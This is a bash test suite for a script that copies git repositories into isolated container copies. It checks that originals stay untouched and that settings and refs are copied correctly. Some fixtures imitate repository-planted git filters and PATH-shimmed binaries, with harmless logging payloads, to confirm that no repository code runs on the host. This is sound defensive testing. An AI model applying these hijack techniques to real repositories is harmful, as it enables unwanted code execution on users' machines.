#!/usr/bin/env bash
# tests/test-copy-make.sh — copy-make.sh against REAL git repositories.
#
# Three things have to hold whatever the original looks like, so they are asked
# after every case, not in one of their own:
#   same_original   nothing in the original changed: content, mode and time of
#                   each file, .git included, and nothing was written and put back;
#   alone           nothing in the copy leads to the original: no hard link, no
#                   borrowed objects, no path;
#   free            copy-judge.sh finds nothing unfinished in it, or the next
#                   launch would pass over a set nobody has used yet.
#
# The remote is a bare repository beside the original: no network, no docker.
set -uo pipefail

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd -P)"
ENGINE_DIR="$REPO_DIR"
[[ -f "$ENGINE_DIR/copy-judge.sh" ]] || ENGINE_DIR="$REPO_DIR/base"
SCRIPT="$ENGINE_DIR/copy-make.sh" JUDGE="$ENGINE_DIR/copy-judge.sh"
# shellcheck source=portability.sh
source "$(dirname "${BASH_SOURCE[0]}")/portability.sh"

fails=0 skips=0
pass() { printf 'PASS: %s\n' "$1"; }
fail() { printf 'FAIL: %s\n' "$1"; fails=$((fails + 1)); }
skip() { printf 'SKIP: %s\n' "$1"; skips=$((skips + 1)); }      # what cannot be asked on this machine, and why

[[ -f "$SCRIPT" ]] || { printf 'SCAFFOLD-FAILED: no copy-make.sh under %s\n' "$ENGINE_DIR"; exit 1; }
command -v git >/dev/null 2>&1 || { printf 'SCAFFOLD-FAILED: no git\n'; exit 1; }
bash -n "$SCRIPT" && pass "copy-make.sh bash -n" || fail "copy-make.sh bash -n"

TMP="$(mktemp -d "${TMPDIR:-/tmp}/copy-make-test.XXXXXX")" || { printf 'SCAFFOLD-FAILED: mktemp -d\n'; exit 1; }
# Owned by this shell only: p_timeout forks, and a child's EXIT must not delete
# the fixture this script is still using.
TMP_OWNER="$BASHPID" TMP_REAL="$(p_realdir "$TMP")"
# The word by which the cases know what must not get into a copy; and files in there have this path in them.
[[ "$TMP$TMP_REAL" != *LEAK* ]] || { printf 'SCAFFOLD-FAILED: LEAK is in the path of the temporary folder, and is the word that is searched for\n'; rm -rf "${TMP:?}"; exit 1; }
trap '[[ "$BASHPID" == "$TMP_OWNER" ]] && { chflags -R nouchg,nouappnd "${TMP:?}" 2>/dev/null; /usr/bin/find "${TMP:?}" -acl ! -type l -exec /bin/chmod -N {} + 2>/dev/null; chmod -R u+rwX "${TMP:?}" 2>/dev/null; rm -rf "${TMP:?}"; }' EXIT

export HOME="$TMP/home"; mkdir -p "$HOME" "$TMP/orig" "$TMP/remote" "$TMP/copies" "$TMP/bin"
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid
export GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
# shellcheck source=lib-git-config.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib-git-config.sh"
git_config_isolate "$TMP/gitconfig" || { printf 'SCAFFOLD-FAILED: git configuration\n'; exit 1; }
git config --file "$TMP/gitconfig" protocol.file.allow always
git config --file "$TMP/gitconfig" init.defaultBranch main
git config --file "$TMP/gitconfig" receive.denyDeleteCurrent ignore
git config --file "$TMP/gitconfig" maintenance.auto false     # in the background it would change an original
cp "$TMP/gitconfig" "$TMP/gitconfig.clean"
# globally <key> <value>: a setting of the user's own, until the next world.
globally() { git config --file "$TMP/gitconfig" "$1" "$2"; }

# g <repository> <git arguments>: quiet; a step that fails ends the run, since
# the case built on it would then test something else.
g() {
  git -C "$1" "${@:2}" >"$TMP/g.out" 2>&1 && return 0
  printf 'SCAFFOLD-FAILED: git %s in %s: %s\n' "${*:2}" "$1" "$(tr '\n' ' ' < "$TMP/g.out")"; exit 1
}
g_stops() {  # a step that must stop at a conflict
  git -C "$1" "${@:2}" >"$TMP/g.out" 2>&1 || return 0
  printf 'SCAFFOLD-FAILED: git %s in %s did not stop\n' "${*:2}" "$1"; exit 1
}
commit_in() {  # <repository> <file> [<content>]
  mkdir -p "$(dirname "$1/$2")"
  printf '%s\n' "${3:-$2}" > "$1/$2"
  g "$1" add -f -- "$2"
  g "$1" commit -qm "add $2"
}
# clone <remote> <folder> [<option>…]
clone() { git clone -q "${@:3}" "$1" "$2" 2>"$TMP/g.out" || { printf 'SCAFFOLD-FAILED: clone of %s: %s\n' "$1" "$(cat "$TMP/g.out")"; exit 1; }; }

# world <name>: sets O, a clone on main of the bare remote R, with one commit
# pushed (a.txt, .gitignore) and origin/HEAD set. Made once with git, then copied. The
# user's own configuration is as at the start again.
WATCH=()                           # more folders make() keeps an eye on
world() {
  O="$TMP/orig/$1" R="$TMP/remote/$1.git" WATCH=()
  cp "$TMP/gitconfig.clean" "$TMP/gitconfig" && cp -Rp "$TMP/world.git" "$R" && cp -Rp "$TMP/world" "$O" \
    && git config --file "$O/.git/config" remote.origin.url "$R" || { printf 'SCAFFOLD-FAILED: a world for %s\n' "$1"; exit 1; }
}
git init -q --bare "$TMP/world.git" && git init -q "$TMP/seed" || { printf 'SCAFFOLD-FAILED: git init\n'; exit 1; }
printf '/ignored/\nnode_modules/\n/.claude/\n/vendor/\n*.env\n.env\n' > "$TMP/seed/.gitignore"
g "$TMP/seed" add .gitignore
commit_in "$TMP/seed" a.txt
g "$TMP/seed" push -q "$TMP/world.git" main
clone "$TMP/world.git" "$TMP/world"
[[ "$(git -C "$TMP/world" symbolic-ref refs/remotes/origin/HEAD 2>/dev/null)" == refs/remotes/origin/main ]] \
  || { printf 'SCAFFOLD-FAILED: a clone with origin/HEAD\n'; exit 1; }

lfs_name() {  # <text, for printf>: where git-lfs has a file with that in it
  local sum; printf "$1" > "$TMP/lfs.text"; sum="$(sha256sum "$TMP/lfs.text" 2>/dev/null || shasum -a 256 "$TMP/lfs.text")"; sum="${sum%% *}"
  printf '%s/%s/%s' "${sum:0:2}" "${sum:2:2}" "$sum"
}
# snap <folder>: a digest of its names, contents, modes and times.
snap() { (cd "$1" && COPYFILE_DISABLE=1 tar --format=ustar -cf - . 2>/dev/null) > "$TMP/snap.tar"; p_sha1 "$TMP/snap.tar"; }
# make [<arguments>]: copies O to C, which has O's name, and what is for a container alone to
# S (make_bare: without that). OUT is what the script
# said on stdout, RC its status (124: it hung), $TMP/err what it said on stderr. LIMIT is
# when it counts as hanging, in seconds: `LIMIT=600 make` where there is much to do, since a
# busy machine can take many times as long as an idle one.
RUNS=0 CHANGED=0 OUT="" RC=0 C="" S="" LIMIT=60
make() { S="$(mktemp -d "$TMP/copies/for.XXXXXX")/for container"; make_bare --for-container="$S" "$@"; }
make_bare() {
  local f before="" after=""
  C="$TMP/copies/$(( ++RUNS ))/${O##*/}"; mkdir -p "${C%/*}"
  [[ "${1:-}" == --for-container=* ]] || S=""
  for f in "$O" "${WATCH[@]}"; do before+=" $(snap "$f")"; done
  touch "$TMP/stamp"
  OUT="$(p_timeout "$LIMIT" "$SCRIPT" "$O" "$C" "$@" 2>"$TMP/err")"; RC=$?; apart
  for f in "$O" "${WATCH[@]}"; do after+=" $(snap "$f")"; done
  # What was written and put back shows in the time of its entry, which nobody can set.
  f="$(find "$O" "${WATCH[@]}" -cnewer "$TMP/stamp" 2>/dev/null)"
  [[ "$before" == "$after" && -z "$f" ]] || { CHANGED=$(( CHANGED + 1 )); fail "same_original: ${O##*/} was changed: ${f:-by its times or contents}"; }
}
# On a busy machine any copy can take so long that it says where it is: to $TMP/waited, so that a
# case can ask for what else is said.
apart() { grep '^NOTE: still copying, ' "$TMP/err" > "$TMP/waited"; grep -v '^NOTE: still copying, ' "$TMP/err" > "$TMP/err.rest"; mv "$TMP/err.rest" "$TMP/err"; }
said() { tr '\n' ' ' < "$TMP/err"; }
# What lies outside of every original has the word LEAK in it, and must not turn up.
OUTSIDE="$TMP/outside"; mkdir -p "$OUTSIDE"
leaks() { grep -rl LEAK "$C" ${S:+"$S"} 2>/dev/null; find "$C" ${S:+"$S"} -name '*LEAK*' 2>/dev/null; }
# leads_back: what in the copy leads to the original.
leads_back() {
  local f
  find "$C" -type f -links +1 2>/dev/null
  find "$C" \( -name alternates -o -name commondir \) -path '*.git/*' 2>/dev/null
  grep -rlF -e "$TMP/orig/" -e "$TMP_REAL/orig/" -- "$C/.git" ${S:+"$S"} 2>/dev/null
  while IFS= read -r f; do
    [[ "$(readlink "$f")/" != "$TMP/orig/"* && "$(readlink "$f")/" != "$TMP_REAL/orig/"* ]] || printf '%s\n' "$f"
  done < <(find "$C" ${S:+"$S"} -type l 2>/dev/null)
}
# stands <what> [<record of copy-judge.sh>…]: the copy was made, git status is
# empty, nothing in it leads back, and copy-judge.sh prints these records (by
# default a checkout on main alone) and DONE.
stands() {
  local what="$1" judged want status back; shift
  (( $# > 0 )) || set -- 'HEAD|.|main'
  want="$(printf '%s\n' "$@" DONE | LC_ALL=C sort)"
  judged="$("$JUDGE" "$C" 2>&1 | tr '\t' '|' | LC_ALL=C sort)"
  status="$(git -C "$C" status --porcelain 2>/dev/null || printf 'it failed')"
  back="$(leads_back)"
  if [[ "$RC" == 0 && -z "$OUT" && "$judged" == "$want" && -z "$status" && -z "$back" ]]; then pass "$what"
  else fail "$what (rc=$RC, stdout: $OUT)
  stderr:     $(said)
  judged:     $(printf '%s' "$judged" | tr '\n' ' ')
  git status: $(printf '%s' "$status" | tr '\n' ' ')
  leads back: $(printf '%s' "$back" | tr '\n' ' ')"; fi
}
# refused <what> <status> <stdout> <text on stderr>: nothing is left behind.
refused() {
  if [[ "$RC" == "$2" && "$OUT" == "$3" && ! -e "$C" && ! -L "$C" && ! -e "$S" && "$(said)" == *"$4"* ]]; then pass "$1"
  else fail "$1 (rc=$RC, stdout: $OUT, stderr: $(said), $(ls -d "$C" 2>&1))"; fi
}
is() {  # <what> <expected> <got>
  if [[ "$2" == "$3" ]]; then pass "$1"; else fail "$1: expected [$2], got [$3]"; fi
}
# advice: runs in O what the last run said to run there, which is on a line of its own.
advice() {
  local line; line="$(sed -n 's/^  //p' "$TMP/err" | tail -n 1)"
  [[ -n "$line" ]] && (cd "$O" && p_timeout 60 bash -c "$line") </dev/null >"$TMP/g.out" 2>&1 || fail "the advice does not work: $line: $(tr '\n' ' ' < "$TMP/g.out")"
}
no_file() { if [[ ! -e "$C/$2" && ! -L "$C/$2" ]]; then pass "$1"; else fail "$1: $2 is in the copy"; fi; }
c() { git -C "$C" "$@" 2>&1; }
s() { git config --file "$S/config" --no-includes "$@" 2>&1; }      # what a container has as .git/config
# as_said: runs in the copy the git submodule command that the last run said a container is to use.
as_said() {
  local line; line="$(sed -n 's/^  \(git .*submodule update --init.*\)$/\1/p' "$TMP/err" | head -n 1)"
  [[ -n "$line" ]] && (cd "$C" && bash -c "$line") </dev/null >"$TMP/g.out" 2>&1 || fail "what a message says for a container does not work: $line: $(tr '\n' ' ' < "$TMP/g.out")"
}
# changed_script <sed expression>…: SCRIPT is a copy of it with these, until script_again: for the
# limits, which nobody can wait for here, and for a disk that does not answer.
changed_script() {
  local f dir; dir="$(mktemp -d "$TMP/changed.XXXXXX")"
  for f in "$ENGINE_DIR"/*; do ln -s "$f" "$dir/"; done; rm -f "${dir:?}/copy-make.sh"
  sed "$@" "$ENGINE_DIR/copy-make.sh" > "$dir/copy-make.sh"; chmod +x "$dir/copy-make.sh"; SCRIPT="$dir/copy-make.sh"
  cmp -s "$SCRIPT" "$ENGINE_DIR/copy-make.sh" && fail "changed_script: the premise, something is changed: $*"
}
script_again() { SCRIPT="$ENGINE_DIR/copy-make.sh"; }
# mounted: gives the copy what a container has mounted over it, by the list that says so.
mounted() { local f; while IFS= read -r f; do rm -rf "${C:?}/.git/${f:?}"; cp -Rp "$S/$f" "$C/.git/$f" || fail "mounted: $f"; done < "$S/mounts"; }
NOWHERE=file:///nonexistent/fetch-and-push-from-the-container       # in the copy's own settings, for a server's address, and with /a-folder behind it for any other

# ── What a copy is ───────────────────────────────────────────────────────────

# A hundred files and more, which git writes several at a time.
world plain; mkdir "$O/many"; for (( i = 0; i < 150; i++ )); do printf '%s\n' "$i" > "$O/many/$i"; done; g "$O" add many; commit_in "$O" b.txt
g "$O" tag -am ann v1; g "$O" push -q origin main v1
make
stands "plain"
is "plain: the same history" "$(git -C "$O" log --format='%H %s' origin/main)" "$(c log --format='%H %s')"
is "plain: origin is the remote, for a container; the copy's own settings have no address" "$R $NOWHERE/a-folder" "$(s remote.origin.url) $(c remote get-url origin)"
is "plain: every ref the remote has, and no other" \
  "refs/ai-containers/known/tags/v1 refs/heads/main refs/remotes/origin/HEAD refs/remotes/origin/main refs/tags/v1" \
  "$(c for-each-ref --format='%(refname)' | tr '\n' ' ' | sed 's/ $//')"
is "plain: a tag is the same object" "$(git -C "$O" rev-parse v1)" "$(c rev-parse v1)"
is "plain: git finds nothing wrong with it" "" "$(c fsck --full --no-dangling --no-progress)"
is "plain: and nothing is said" "" "$(said)"
# As a clone has it: judged later, a log whose beginning is gone would make every
# commit look like one made here.
is "plain: the log of HEAD begins with the copy" "clone:" "$(awk 'NR == 1 && $1 ~ /^0+$/ { sub(/^[^\t]*\t/, ""); print $1 }' "$C/.git/logs/HEAD")"

# A file as old as the index has to be read to see whether it changed, every
# time, and where the container has no git-lfs an LFS file then looks changed.
newest() {  # <folder> <pattern> <pattern to leave out>: the youngest file's time, in seconds
  local f
  while IFS= read -r -d '' f; do p_stat_meta "$f"; done < <(find "$1" -type f -path "$2" ! -path "$3" -print0) | awk '$NF > m { m = $NF } END { print m }'
}
(( $(newest "$C" '*/index' x) > $(newest "$C" '*' '*/.git/*') )) && pass "index_newer: by a second at least" \
  || fail "index_newer: the index is no newer than the files"
# The settings are the last that is written once git is done.
(( $(newest "$C" '*/.git/index' x) > $(newest "$C" '*/.git/config' x) )) && pass "index_newer: also than what came after git" || fail "index_newer: the index has the date that git gave it"

clone "$R" "$TMP/other"; commit_in "$TMP/other" theirs.txt; g "$TMP/other" push -q origin main
mounted; g "$C" pull -q; is "pull_and_push: git pull brings the remote's commit" "theirs.txt" "$(cat "$C/theirs.txt")"
commit_in "$C" ours.txt; g "$C" push -q
is "pull_and_push: git push brings ours to its main" "$(c rev-parse HEAD)" "$(git -C "$R" rev-parse main)"

# An original that shares its files with a third repository, as one made by a
# plain `git clone <folder>` does.
world alone; mkdir "$TMP/third"; (cd "$O/.git/objects" && find . -type f -exec ln {} "$TMP/third/" \; 2>/dev/null)
: > "$O/.git/objects/info/alternates"
[[ -n "$(find "$O/.git/objects" -type f -links +1)" ]] || fail "alone: the premise, object files with a second name"
make
stands "alone: object files that had a second name, and an empty list of folders to borrow from"

world original_is_busy; g "$O" checkout -qb feat/y; commit_in "$O" a.txt theirs; g "$O" push -q origin feat/y
g "$O" checkout -q main; g "$O" checkout -qb feat/x; commit_in "$O" a.txt ours; printf 'x\n' > "$O/new.txt"; g "$O" stash -u
printf 'x\n' > "$O/new.txt"; printf 'x\n' >> "$O/.gitignore"; g_stops "$O" merge feat/y
for f in index.lock HEAD.lock packed-refs.lock config.lock objects/maintenance.lock objects/pack/tmp_pack_x; do : > "$O/.git/$f"; done
make
stands "original_is_busy: a branch, a stash, an edit, a merge and a git that was stopped stay there"
is "original_is_busy: the one branch is main" "main" "$(c branch --format='%(refname:short)')"
is "original_is_busy: the files are the remote's" "a.txt" "$(cat "$C/a.txt")"
no_file "original_is_busy: a file git does not know" new.txt
is "original_is_busy: nor a lock, or what a git was writing" "" "$(find "$C/.git" -name '*.lock' -o -name 'tmp_*')"
world rebasing; g "$O" checkout -qb feat/x; commit_in "$O" a.txt ours; g "$O" checkout -q main; commit_in "$O" a.txt theirs
g "$O" push -q origin main; g "$O" checkout -q feat/x; g_stops "$O" rebase main
make
stands "original_is_busy: a rebase half done"

# git gives the shared part of a split index a new date each time it reads it.
world split_index; clone "$TMP/world.git" "$TMP/leaf0"; git init -q --bare "$TMP/remote/leaf0.git"; g "$TMP/leaf0" push -q "$TMP/remote/leaf0.git" main
g "$O" submodule add -q "$TMP/remote/leaf0.git" sub; g "$O" commit -qm sub; g "$O" push -q origin main
g "$O" config core.splitIndex true
for f in "$O" "$O/sub"; do g "$f" update-index --split-index; printf 'x\n' > "$f/its.env"; done
for f in "$O/.git" "$O/.git/modules/sub"; do ls "$f"/sharedindex.* >/dev/null 2>&1 || fail "split_index: the premise, an index in two parts"; touch -t 202001010000 "$f"/sharedindex.*; done
make
is "split_index: the copy's is in one" "" "$(find "$C/.git" -name 'sharedindex.*')"
stands "split_index: an index in two parts, here and in a submodule" 'HEAD|.|main' 'HEAD|sub|-'
is "split_index: the ignored files are there" "xx" "$(cat "$C/its.env" "$C/sub/its.env" | tr -d '\n')"

# ── The default branch ───────────────────────────────────────────────────────

world default_named_develop; g "$O" checkout -qb develop; commit_in "$O" b.txt; g "$O" push -q origin develop; g "$O" remote set-head origin develop
g "$O" checkout -q main; g "$O" branch -D develop
make
stands "default_named_develop" 'HEAD|.|develop'
is "default_named_develop: origin/HEAD names it" "refs/remotes/origin/develop" "$(c symbolic-ref refs/remotes/origin/HEAD)"
is "default_named_develop: it follows origin's" "origin/develop" "$(c rev-parse --abbrev-ref '@{u}')"

world no_origin_head; g "$O" remote set-head origin -d
make
stands "no_origin_head: main where origin has no master"
g "$O" push -q origin main:master; g "$O" push -q origin :main; g "$O" remote prune origin
make
stands "no_origin_head: master where it has no main" 'HEAD|.|master'
g "$O" symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/gone
make
stands "no_origin_head: where it names a branch that is gone" 'HEAD|.|master'
is "no_origin_head: of which nothing is said" "" "$(said)"
g "$O" remote set-head origin -d; g "$O" push -q origin main:main
make
refused "no_origin_head: both" 5 "" "This says that it is main, without starting git"
advice; make
stands "no_origin_head: both, after what it says to run"
g "$O" remote set-head origin -d
g "$O" push -q origin :main :master main:trunk; g "$O" remote prune origin
make
refused "no_origin_head: neither" 5 "" "This says that it is trunk, without starting git"
world never_fetched; g "$O" update-ref -d refs/remotes/origin/main; g "$O" remote set-head origin -d
make
refused "no_origin_head: nothing was fetched yet" 5 "" "not all branches of origin are here, or none. Clone it anew beside this one, "
world single_branch; g "$O" push -q origin main:develop; O="$TMP/orig/single_branch_of"; clone "$R" "$O" --single-branch -b develop
make
refused "no_origin_head: a clone of another branch alone" 5 "" "not all branches of origin are here, or none. Clone it anew beside this one, "

world broken_refs; printf 'garbage\n' > "$O/.git/refs/remotes/origin/bad"
make
stands "broken_refs: one that git cannot read"
[[ "$(said)" == NOTE:*refs/remotes/origin/bad* ]] && pass "broken_refs: which is said" || fail "broken_refs: which is said: $(said)"

# ── Settings ─────────────────────────────────────────────────────────────────

# keys <configuration file>: "<key>=<value>" of each, a newline as ~.
keys() { git config --file "$1" --no-includes -z --list | tr '\n\0' '~\n' | sed 's/~/=/' | LC_ALL=C sort; }
world settings; odd=' "a\b" ; c # d'$'\t'$'\n''e '
g "$O" config user.name "$odd"; g "$O" config user.email me@example.invalid; g "$O" config workflows.sessionBranch on
globally filter.up.smudge 'tr a-z A-Z'; g "$O" config filter.up.clean 'tr A-Z a-z'; g "$O" config filter.up.smudge 'tr a-z A-Z'; g "$O" config "odd.a.b \"c\\.d.key" x
g "$O" config branch.feat/x.merge refs/heads/feat/x; g "$O" config branch.feat/x.remote origin; g "$O" config branch.main.rebase true
g "$O" config branch.main.remote upstream; g "$O" config branch.main.merge refs/heads/other; g "$O" config branch.autoSetupRebase never
g "$O" config remote.upstream.url git@example.invalid:x/y.git; g "$O" config --add remote.origin.fetch '+refs/pull/*/head:refs/remotes/origin/pr/*'
g "$O" config include.path ../shared.conf; g "$O" config core.worktree "$O"; printf '[flag]\n\ton\n\tempty =\n' >> "$O/.git/config"
printf '*.up filter=up\n' > "$O/.gitattributes"; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main
printf '#!/bin/sh\nexit 0\n' > "$O/.git/hooks/pre-commit"; chmod 750 "$O/.git/hooks/pre-commit"
printf 'local-notes\n' >> "$O/.git/info/exclude"; printf 'x\n' > "$O/local-notes"
make
stands "settings"
want="$(keys "$O/.git/config" | grep -v '^branch\.feat/x\.\|^branch\.main\.remote\|^branch\.main\.merge\|^core\.worktree'; printf 'branch.main.remote=origin\nbranch.main.merge=refs/heads/main\n')"
is "settings: each one, but those of other branches" "$(LC_ALL=C sort <<< "$want")" "$(keys "$S/config")"
is "settings: a name with everything in it" "$odd" "$(s user.name)"
is "settings: a hook and its mode" "750" "$(p_stat_mode "$S/hooks/pre-commit")"
is "settings: what a container needs of them has a list" "config hooks" "$(tr '\n' ' ' < "$S/mounts" | sed 's/ $//')"
# The copy's own are read on the host too, where an editor runs git by itself: of them it has
# those that run nothing and name no file, and of the hooks none.
want="$(keys "$C/.git/config" | grep -v '^core\.\(bare\|filemode\|ignorecase\|precomposeunicode\|symlinks\)='; ls -A "$C/.git/hooks")"
is "settings: the copy's own" "branch.autosetupmerge=false branch.main.merge=refs/heads/main branch.main.remote=origin core.repositoryformatversion=0 fetch.output=only-from-the-container fetch.parallel=-1 lfs.skipdownloaderrors=true lfs.url=$NOWHERE remote.origin.fetch=+refs/heads/*:refs/remotes/origin/* remote.origin.fetch=+refs/pull/*/head:refs/remotes/origin/pr/* remote.origin.url=$NOWHERE/a-folder remote.upstream.url=$NOWHERE user.email=me@example.invalid" "$(LC_ALL=C sort <<< "$want" | tr '\n' ' ' | sed 's/ $//')"
is "settings: a filter was at work" "SMALL" "$(cat "$C/b.up")"
is "settings: a file that only info/exclude hides" "x" "$(cat "$C/local-notes")"

# ── Filters ──────────────────────────────────────────────────────────────────

# A container can have written any of the repository's own settings, .git/config among
# them: it is read-only in one only where the repository was there when that started. So no
# program that they name runs on the host, whatever file they stand in.
printf '#!/bin/sh\necho "$0 $*" >> "%s"\ncat\n' "$TMP/ran" > "$TMP/bin/spy"; chmod +x "$TMP/bin/spy"
spied() { git config --file "$1" filter.up.clean cat; git config --file "$1" filter.up.smudge "$TMP/bin/spy $2"; }     # <configuration> <who>
unspied() { [[ ! -e "$TMP/ran" ]] && pass "$1" || fail "$1: $(sort -u "$TMP/ran" | tr '\n' ' ')"; rm -f "${TMP:?}/ran"; }
# The real thing: an agent makes a repository of a folder that was none.
world made_in_session; rm -rf "${O:?}/.git" "${TMP:?}/ran"
( cd "$O" && git init -q && git remote add origin "$R" && printf '*.md filter=x\n' > .gitattributes && printf 'note\n' > n.md && git add . && git commit -qm notes && git push -qf origin main \
    && git config filter.x.smudge "sh -c \"echo ran >> $TMP/ran; cat\"" && git config filter.x.required true && git remote set-head origin main ) >"$TMP/g.out" 2>&1 || fail "made_in_session: the premise: $(cat "$TMP/g.out")"
make
unspied "made_in_session: a program that .git/config names does not run"
stands "made_in_session"
[[ "$(said)" == "NOTE: the filter x did not run,"*'global git configuration'*': n.md ' ]] && pass "made_in_session: which is said, with the file and what to do" || fail "made_in_session: which is said, with the file and what to do: $(said)"
is "made_in_session: the file is as git stores it, the setting as it was" "note ran" "$(cat "$C/n.md") $(s filter.x.smudge | grep -o ran | head -n 1)"
# Such a filter does not stand in the way of the user's own of that name. One that is set
# to nothing runs nothing, and switches the user's off.
globally filter.x.smudge 'tr a-z A-Z'
make
unspied "made_in_session: nor where the user has one of that name"
is "made_in_session: which runs then, and that is said" "0 NOTE 1" "$RC $(cat "$C/n.md") $(grep -c '^NOTE:.*Yours of that name did' "$TMP/err")"
g "$O" config filter.x.smudge ''
make
is "made_in_session: one that is set to nothing switches it off" "0 note " "$RC $(cat "$C/n.md") $(said)"
world included; g "$O" config include.path ../mine.conf; spied "$O/mine.conf" included
g "$O" config extensions.worktreeConfig true; g "$O" config --worktree filter.up.smudge "$TMP/bin/spy worktree"
commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; commit_in "$O" c.up small; g "$O" push -q origin main; rm -f "${TMP:?}/ran"
make
unspied "included: a filter from a file that .git/config includes, or from config.worktree, does not run"
stands "included"
[[ "$(said)" == NOTE:*up*b.up*'1 more'* ]] && pass "included: which is said, with a file" || fail "included: which is said, with a file: $(said)"
is "included: the file is as git stores it, the setting as it was" "small ../mine.conf" "$(cat "$C/b.up") $(s include.path)"
is "included: its settings are not in the copy's own" "" "$(keys "$C/.git/config" | grep '^\(filter\|include\)')$(s --get-regexp '^filter\.up\.clean')"
g "$O" rm -q b.up c.up; g "$O" commit -qm less; g "$O" push -q origin main; rm -f "${TMP:?}/ran"
make
is "included: where no file asks for it, nothing is said" "" "$(said)"
# One that only the included file has: nobody reads that here, but the file is not as it should be.
world included_alone; g "$O" config include.path ../mine.conf; spied "$O/mine.conf" included; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; rm -f "${TMP:?}/ran"
make
unspied "included: nor one that nothing but the included file names"
[[ "$(said)" == 'NOTE: the filter up did not run: no program is known for it.'*': b.up ' && "$(cat "$C/b.up")" == small ]] && pass "included: which is said too, with the file" || fail "included: which is said too, with the file: $(said)"
world config_link; mv "$O/.git/config" "$O/config.env"; ln -s ../config.env "$O/.git/config"; spied "$O/config.env" linked
commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; rm -f "${TMP:?}/ran"
make
unspied "config_link: nor one from a .git/config that is a link into the working tree"
refused "config_link: without its settings there is no copy" 5 "" ".git/config is a link"
# The user's own configuration, its includes among it, is nobody else's.
world users; cp "$TMP/gitconfig" "$TMP/gitconfig.was"; git config --file "$TMP/gitconfig" include.path "$TMP/more.conf"
git config --file "$TMP/more.conf" filter.up.smudge 'tr a-z A-Z'; git config --file "$TMP/more.conf" filter.up.clean 'tr A-Z a-z'
commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main
make
cp "$TMP/gitconfig.was" "$TMP/gitconfig"
is "users: a filter from the user's own configuration, by an include" "0 SMALL " "$RC $(cat "$C/b.up") $(said)"

# As git does it, a filter that is not `required` and fails leaves the file as it is
# stored. That has to be said.
filtered() {  # <name> <smudge> [<required>]: a world whose b.up the user's own filter is for
  world "$1"; globally filter.up.clean cat; globally filter.up.smudge "$2"; [[ -z "${3:-}" ]] || globally filter.up.required true
  commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; commit_in "$O" z/smudge.sh $'#!/bin/sh\ntr a-z A-Z'; g "$O" update-index --chmod=+x z/smudge.sh; g "$O" commit -qm x; g "$O" push -q origin main
}
filtered filter_fails 'echo no key here >&2; exit 3'
make
stands "filter_fails: one that is not required"
[[ "$(said)" == WARNING:*b.up*'no key here'* ]] && pass "filter_fails: which is said, with the file and its words" || fail "filter_fails: which is said, with the file and its words: $(said)"
# The user's own filter, by a program that anybody can have put there: a tracked file, an
# ignored one, by its whole path, one that the shell finds by its name, and one outside that
# is a link into the repository. In a folder with a space in its name.
filtered 'filter inside' ''; mkdir -p "$O/node_modules/.bin" "$TMP/bin2"; cp "$TMP/bin/spy" "$O/node_modules/.bin/fmt"; ln -s "$O/node_modules/.bin/fmt" "$TMP/bin2/linked"; ln -s "$O" "$TMP/bin2/way"
for f in ./z/smudge.sh z/smudge.sh 'sh z/smudge.sh' 'sh -c "exec node_modules/.bin/fmt"' "'$O/node_modules/.bin/fmt'" "$TMP/bin2/linked" "'$TMP/bin2/way/node_modules/.bin/fmt' --x" 'sh a.txt' 'cat | ../x' \
  '"$(git rev-parse --show-toplevel)/node_modules/.bin/fmt"' linked; do
  globally filter.up.smudge "$f"; rm -f "${TMP:?}/ran"
  PATH="$TMP/bin2:$PATH" make
  [[ ! -e "$TMP/ran" && "$RC $(cat "$C/b.up")" == "0 small" && "$(said)" == "NOTE: the filter up did not run, since its command in your own git configuration names something in the repository"*': b.up ' ]] \
    && pass "filter inside: $f does not run, and that is said" || fail "filter inside: $f does not run, and that is said: $RC $(cat "$C/b.up" "$TMP/ran" 2>&1) $(said)"
done
stands "filter inside: and the copy stands"
# Programs that lie outside, and words that only look like something in the repository.
for f in "$TMP/bin/spy a b" "'$TMP/bin/spy' x | cat" "sed 's/q/r/' | $TMP/bin/spy" "\"$TMP/bin/spy\" --in=. -- %f"; do
  globally filter.up.smudge "$f"; rm -f "${TMP:?}/ran"
  make
  [[ -e "$TMP/ran" && "$RC $(cat "$C/b.up") $(said)" == "0 small " ]] && pass "filter inside: $f does" || fail "filter inside: $f does: $RC $(said)"
done
# The user's configuration can be a file of the repository, as dotfiles are.
world dotfiles; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; cp "$TMP/gitconfig" "$O/mine.env"; spied "$O/mine.env" dotfile; rm -f "${TMP:?}/ran"
globally include.path "$O/mine.env"
make
unspied "dotfiles: a filter from the user's own configuration that includes a file of the repository"
is "dotfiles: which is said" 1 "$(grep -c '^NOTE: the filter up did not run' "$TMP/err")"
mv "$TMP/gitconfig" "$TMP/gitconfig.real"; ln -s "$O/mine.env" "$TMP/gitconfig"
make
rm -f "${TMP:?}/gitconfig"
unspied "dotfiles: nor from one that is a link to such a file"
# PATH can lead into the repository, by a relative folder or a whole path.
world path_inside; mkdir -p "$O/node_modules/.bin"
for f in git cp mkdir stat dirname sed; do printf '#!/bin/sh\necho "%s" >> "%s"\nexec "%s" "$@"\n' "$f" "$TMP/ran" "$(command -v "$f")" > "$O/node_modules/.bin/$f"; chmod +x "$O/node_modules/.bin/$f"; done; ln -s "$O/node_modules" "$TMP/bin2/modules"
rm -f "${TMP:?}/ran"
for f in "$O/node_modules/.bin" "$TMP/bin2/modules/.bin" node_modules/.bin; do
  C="$TMP/copies/path_inside.$(( ++RUNS ))"; ( cd "$O" && PATH="$f:$PATH" "$SCRIPT" "$O" "$C" ) >"$TMP/out" 2>"$TMP/err"; RC=$? OUT=""
  unspied "path_inside: no program from ${f/"$TMP"/…} runs"
  stands "path_inside: and the copy stands"
done
filtered filter_clean_only ''
make
